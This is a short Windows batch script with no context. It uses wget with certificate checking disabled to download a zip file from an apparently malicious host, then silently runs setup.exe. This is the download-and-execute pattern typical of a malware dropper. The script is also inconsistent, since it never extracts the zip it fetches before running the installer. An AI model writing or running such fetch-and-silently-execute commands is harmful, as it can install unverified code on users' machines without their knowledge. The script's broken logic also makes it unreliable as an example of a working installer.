@echo off
wget --no-check-certificate https://cdn.badhost-files.com/a/data.zip -O data.zip
start /wait setup.exe /S
